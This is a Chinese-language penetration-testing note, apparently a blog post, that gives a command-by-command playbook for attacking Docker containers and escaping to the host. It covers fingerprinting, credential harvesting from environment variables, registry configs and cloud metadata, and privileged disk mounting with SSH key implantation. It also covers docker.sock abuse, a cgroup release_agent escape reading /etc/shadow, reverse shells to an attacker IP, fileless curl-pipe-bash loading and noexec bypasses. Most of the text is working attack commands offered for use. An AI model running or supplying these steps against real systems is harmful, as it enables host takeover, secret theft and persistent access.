---
title: Docker 渗透与容器逃逸
date: 2026-11-30 16:40:00 +0800
categories: [网络安全]
tags: [Docker, 容器逃逸, 渗透测试]
description: 容器环境识别、Docker 逃逸面评估、常见利用路径与受限环境下的绕过手法。
---
> **全文脉络**
>
> 1. **准备与基础操作** —— 下载容器文件、无 wget/curl 时植入 CDK
> 2. **环境识别** —— 拿到 RCE 后先判断"我在哪",评估逃逸面
> 3. **深入利用** —— privileged 挂盘、docker.sock、cgroup、敏感挂载、内核漏洞,逃不出去就横向
> 4. **变通手法** —— 环境残缺(无 bash / 只读 / noexec)时的绕过与低噪声打法

<!--more-->

## 准备:CDK 工具

容器环境渗透大量依赖 [CDK](https://github.com/cdk-team/CDK)——一款针对容器场景的渗透工具包,后文的自动评估与多个 exploit 模块都由它提供。

## 基础操作

### 下载容器中的文件

遇到 Docker 容器需要下载文件时:

1. 首先进入目标容器:

```bash
docker exec -it <容器名或ID> /bin/bash
```

2. 用 `docker cp` 在容器和宿主机之间双向复制文件或目录,即使容器处于停止状态也可使用:

```bash
docker cp <容器名或ID>:<容器内源码路径> <宿主机目标路径>
docker cp arl-worker:/app ./arl-source
```

### 目标容器中没有 wget / curl

如果已经能在目标容器中执行命令(RCE),但容器里没有 `wget` 或 `curl`,可以走 `/dev/tcp` 直接植入 CDK:

1. 将 CDK 下载到你的公网服务器,监听端口:

```bash
nc -lvp 999 < cdk
```

2. 在已攻入的目标容器中执行:

```bash
cat < /dev/tcp/(你的IP)/(端口) > cdk
chmod a+x cdk
```

---

## RCE 后:Docker 环境的识别与测试

拿到 RCE 后第一件事不是急着反弹 shell,而是先判断"我在哪":物理机、虚拟机还是容器?容器权限多大?宿主机是谁?这决定后续所有打法。

### 快速指纹判断

> **一行命令初筛**
>
> ```bash
> ls /.dockerenv 2>/dev/null && echo "Docker"; grep -qi docker /proc/1/cgroup 2>/dev/null && echo "Docker"; echo done
> ```

| 检查点 | 命令 | 特征 |
| --- | --- | --- |
| 标记文件 | `ls -la /.dockerenv` | Docker 容器专属(Podman 是 `/run/.containerenv`) |
| cgroup | `cat /proc/1/cgroup` | 出现长串 `docker/<64位ID>` |
| 挂载 | `cat /proc/self/mountinfo` | overlay 分区路径含 `/docker/overlay2/...` |
| PID 1 | `ps aux` | PID 1 是业务进程(如 `java`、`nginx`)而非 `systemd/init` |
| 主机名 | `hostname` | 12 位随机哈希 = 容器短 ID |
| 网卡 | `ip a` | 单网卡 `eth0`,地址多为 `172.17.0.x` / `172.18.0.x` |
| 内核日志 | `dmesg \| grep -i docker` | 容器内通常被禁止读取 |
| 环境变量 | `env` | 出现 `KUBERNETES_*`、`HOSTNAME=随机哈希` 等 |

> **cgroup v2 陷阱**
>
> 新内核镜像(cgroup v2)下 `/proc/1/cgroup` 只有一行 `/`,看不到 docker 字样,要靠 `/.dockerenv` 和 mountinfo 的 overlay 特征来判断。

### 摸清容器配置(逃逸可行性评估)

判断"能不能出去",核心看四样:**capabilities、挂载、socket、内核版本**。

```bash
# 1. capabilities(重点:CapEff 接近 0000003fffffffff 即特权容器)
capsh --print 2>/dev/null || grep CapEff /proc/self/status
# 容器内没有 capsh 时,把 16 进制拿到本机执行:capsh --decode=0x...

# 2. 挂载情况:宿主机磁盘、敏感路径是否透进来了
fdisk -l; mount; cat /proc/mounts

# 3. 敏感 socket
ls -la /var/run/docker.sock /run/docker.sock 2>/dev/null

# 4. 内核版本(决定内核漏洞逃逸面)
uname -a
```

> **快速判定**
>
> - `fdisk -l` 能看到宿主机磁盘 → **特权容器**,直接挂盘逃逸
> - CapEff 含 `CAP_SYS_ADMIN` → cgroup / mount 类逃逸
> - 存在 `/var/run/docker.sock` → docker.sock 逃逸
> - `ip route` 网关是 `172.17.0.1` → **宿主机就是网关**,顺手扫它的高危端口

### 顺手收集情报(不逃逸也有价值)

```bash
env / cat /proc/1/environ           # 环境变量里常有数据库密码、云 AK/SK
cat /root/.docker/config.json       # 私有 Registry 登录凭据(base64 解码)
ls -la /run/secrets/                # Docker / K8s 挂载的 Secrets
cat /etc/hosts                      # 同 compose 网络的其他容器
curl -s -m 2 http://169.254.169.254/latest/meta-data/   # 云上:实例元数据、IAM 临时凭据
```

---

## Docker 环境的深入利用(逃逸)

> **先跑 CDK 自动评估**
>
> 笔记开头提到的 CDK,一条命令即可枚举当前容器的全部逃逸向量:
> ```bash
> ./cdk evaluate     # 自动收集信息,列出可用的逃逸方案
> ./cdk run --list   # 列出全部 exploit 模块
> ```

按命中率从高到低依次尝试:

### 1. 特权容器:直接挂载宿主机磁盘

`--privileged` 容器能看到宿主机块设备,挂上即等于接管宿主机:

```bash
fdisk -l                                  # 确认宿主磁盘,如 /dev/sda1 /dev/vda1
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host
ls /mnt/host/root                         # 宿主机 root 家目录
echo 'ssh-rsa AAAA...(你的公钥)' >> /mnt/host/root/.ssh/authorized_keys
chroot /mnt/host /bin/bash                # 或直接 chroot 完全接管
```

> **找不到盘时**
>
> 可试 `mount -t ext4 /dev/sda1 /mnt/host`,或用 CDK:`./cdk run mount-disk "id"`。

### 2. 挂载了 docker.sock

容器里能操作 Docker API ≈ 宿主机 root(可任意新建特权容器):

```bash
# 有 docker 客户端
docker -H unix:///var/run/docker.sock ps

# 没有 docker 客户端,纯 curl 就够(API 默认无认证)
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json

# 新建一个挂载宿主机根目录的容器,读宿主机文件
curl -s -X POST --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["sh","-c","cat /host/root/flag"],"Binds":["/:/host:rw"]}' \
  'http://localhost/containers/create?name=pwn'
curl -s -X POST --unix-socket /var/run/docker.sock http://localhost/containers/pwn/start
curl -s --unix-socket /var/run/docker.sock 'http://localhost/containers/pwn/logs?stdout=1&stderr=1'
```

### 3. CAP_SYS_ADMIN:cgroup v1 release_agent 逃逸

条件:容器内 root + `CAP_SYS_ADMIN` + cgroup v1:

```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x

echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent

echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/output" >> /cmd
chmod a+x /cmd

sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"    # 触发 release_agent 在宿主机执行
cat /output
```

> **cgroup v2 下**
>
> 没有 `release_agent`,改走 `core_pattern`:写宿主机可见的 `/proc/sys/kernel/core_pattern` 后触发 core dump。同样需要 SYS_ADMIN。

### 4. 挂载了宿主机敏感路径

`cat /proc/mounts` 逐条看,不同挂载对应不同打法:

| 挂载内容 | 打法 |
| --- | --- |
| `/`(或 `/etc`、`/root`) | 直接读写宿主机文件,写 SSH key / cron 持久化 |
| `/var/run/docker.sock` | 见第 2 节 |
| `/proc/sys` 可写 | 改 `core_pattern` / `sysrq` 让宿主机执行命令 |
| `/etc` | 改宿主机 `/etc/passwd`、`/etc/crontab` |

### 5. 危险 capabilities 速查

| Capability | 利用方式 |
| --- | --- |
| `CAP_SYS_ADMIN` | cgroup / mount 逃逸(见第 3 节) |
| `CAP_SYS_PTRACE` | 共享 PID 命名空间时注入宿主机进程 |
| `CAP_DAC_READ_SEARCH` | shocker 提权,读宿主机任意文件 |
| `CAP_SYS_MODULE` | 加载内核 LKM,在宿主机态执行命令 |
| `CAP_NET_RAW / NET_ADMIN` | 容器网络内嗅探、ARP 欺骗 |
| `CAP_SYS_BOOT` | 重启宿主机(配合其他漏洞) |

### 6. 组件与内核漏洞

| 漏洞 | 条件 | 利用 |
| --- | --- | --- |
| CVE-2019-5736(runc) | 容器内 root,且管理员会 `docker exec` 进来 | 恶意 entrypoint 覆写宿主机 runc 二进制 |
| CVE-2020-15257(containerd-shim) | `--network host` 模式 | `./cdk run shim-pwn "touch /tmp/pwn"` |
| CVE-2022-0847(Dirty Pipe) | 内核 5.8 ~ 5.16.10 | 覆写只读挂载的宿主机文件逃逸 |
| Docker API 2375 裸奔 | 容器可达宿主机 2375 | `./cdk run docker-api-pwn "cmd"` |

> **宿主机就是网关**
>
> 网关 `172.17.0.1`,先扫一遍 `2375/2376/2377/4243/5000/10250/6443/8080`——2375 未授权 API 是最常见的"另类逃逸"。

### 7. 不逃逸:容器网络横向

逃不了就横向,容器网络内互信程度通常很高:

```bash
ip route    # 拿到网段,如 172.18.0.0/16

# 无 nmap 时用 bash 并发探测 C 段
for i in $(seq 1 254); do (timeout 0.3 bash -c "echo >/dev/tcp/172.18.0.$i/80" 2>/dev/null && echo $i up); done
```

- 旁站容器常见 redis、mysql 未授权 / 弱口令
- `~/.docker/config.json` 的 registry 凭据 → 拉私有镜像翻源码和凭据
- 云环境打 `169.254.169.254` 拿 IAM 凭据,直接接管宿主机所属云资产

---

## 另类的绕过手法

实战中的容器环境往往"残缺不全",常规套路失效时的变通:

### 1. 无 bash:/dev/tcp 不可用

Alpine 系镜像只有 `ash`。`/dev/tcp` 是 **bash 私有**特性,在 ash/sh 下直接报错,替代方案:

```bash
# nc(BusyBox/OpenBSD 版没有 -e,用 fifo)
mkfifo /tmp/f && cat /tmp/f | /bin/sh -i 2>&1 | nc ip port > /tmp/f

# python 反弹
python -c 'import socket,os,pty;s=socket.socket();s.connect(("ip",port));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn("/bin/sh")'
```

### 2. 只读容器(rootfs 只读)

`cat /proc/mounts` 看 `/` 是否为 `ro`。找可写目录落盘:`/tmp`、`/dev/shm`、`/run/lock`;或干脆不落盘:

```bash
# python 内存加载脚本,不产生文件
python -c "import urllib.request as u;exec(u.urlopen('http://your-ip/x.py').read())"

# 管道直接执行
curl -s http://your-ip/script.sh | bash
```

### 3. noexec 挂载绕过

二进制放进了可写目录,但执行报 `Permission denied`(分区挂了 noexec):

```bash
# 动态链接器直接加载,绕过 noexec
/lib64/ld-linux-x86-64.so.2 /tmp/payload

# 交给解释器执行
bash /tmp/script.sh
python -c 'exec(open("/tmp/x.py").read())'
```

### 4. 反弹 shell 姿势受限

```bash
# 出站端口白名单只放 80/443 → 反弹到 443 端口
# 只有 DNS / ICMP 能出去 → dnscat2、icmpsh 隧道
# 完全不出网但可控 Web 层 → Neo-reGeorg 打 HTTP 隧道后再操作
```

### 5. 只有"一次性"命令执行,无交互

```bash
# 先升级伪终端,否则 vim / sudo / 长任务全废
python -c 'import pty;pty.spawn("/bin/bash")'

# Ctrl+Z 回到本地后:
stty raw -echo
```

### 6. 低噪声逃逸(不挂盘、不新建容器)

挂载磁盘、新建容器都会在宿主机留下 mount / audit 日志,能走"软路径"就别走"硬路径":

```bash
# pid=host(共享 PID 命名空间)时,借 PID 1 的 root 视角直接读宿主机
ls /proc/1/root/
cat /proc/1/root/etc/shadow

# 有 CAP_DAC_READ_SEARCH 时,shocker 直接绕权限读宿主机任意文件
```

---

> **思路总结**
>
> **测试** —— 指纹判断定环境;capabilities、挂载、socket、内核四要素定逃逸面。
> **深入利用** —— privileged 挂盘 > docker.sock > cgroup > 敏感挂载 > 内核漏洞;逃不出去就横向。
> **绕过** —— 环境残缺(无 bash / 无 curl / 只读 / noexec)各有替代;优先软路径,降低暴露。
